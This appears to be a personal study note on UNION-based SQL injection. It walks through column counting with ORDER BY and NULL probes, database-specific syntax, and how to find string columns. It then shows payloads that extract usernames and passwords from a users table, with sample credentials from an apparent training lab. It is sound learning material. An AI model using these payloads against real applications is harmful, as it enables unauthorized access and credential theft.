- Only works when the page DISPLAYS query results back to us — for blind cases see [[SQL Injection — Blind]]
- `UNION` appends a second query's results to the first:
```sql
SELECT a, b FROM table1 UNION SELECT c, d FROM table2
```
- 2 requirements: same number of columns in both queries, compatible data types per column

---
## Step 1: Find the number of columns
**Method A — ORDER BY, increment until it errors**

```bash
' ORDER BY 1--  
' ORDER BY 2--  
' ORDER BY 3-- <- errors here = query has 2 columns
```

- References column by index, don't need real column names
- Error might show directly, generic, or no results at all — any DIFFERENCE = the signal

**Method B — UNION SELECT with NULLs, increment until it stops erroring**

```bash
' UNION SELECT NULL--  
' UNION SELECT NULL,NULL--  
' UNION SELECT NULL,NULL,NULL--
```

- `NULL` works for any data type, so this isolates the COUNT without type errors getting in the way
- Right count = an extra row of nulls appears somewhere — but if the app chokes on nulls (e.g. NullPointerException), this can look identical to "wrong count". Switch to Method A if results are inconsistent.

## Database-specific syntax
- **Oracle**: every SELECT needs a FROM — use `DUAL`: `' UNION SELECT NULL FROM DUAL--`
- **MySQL**: `--` needs a trailing SPACE after it, or use `#` instead
- Full reference: [[SQL Injection Cheat Sheet]]

---
## Step 2: Find which column(s) accept STRING data

```bash
' UNION SELECT 'a',NULL,NULL,NULL--  
' UNION SELECT NULL,'a',NULL,NULL--  
' UNION SELECT NULL,NULL,'a',NULL--  
' UNION SELECT NULL,NULL,NULL,'a'--
```
- Type error (e.g. "varchar to int") = that column can't hold strings
- `'a'` shows up with no error = that column works for extracting text

---
## Step 3: Pull real data
- Need table/column names first — see [[SQL Injection — Examining the Database]] if unknown
```sql
' UNION SELECT username, password FROM users--
```
- Both columns must be string-compatible (from Step 2)

---
## Only ONE string-compatible column? Concatenate values into it
```sql
' UNION SELECT username || '~' || password FROM users--
```
- `||` = Oracle's string concat operator (differs per DB, check cheat sheet)
- Full reference: [[SQL Injection Cheat Sheet]]
- `~` here is just a separator so we can split the combined value back apart when reading results:

```bash
administrator~s3cure  
wiener~peter
```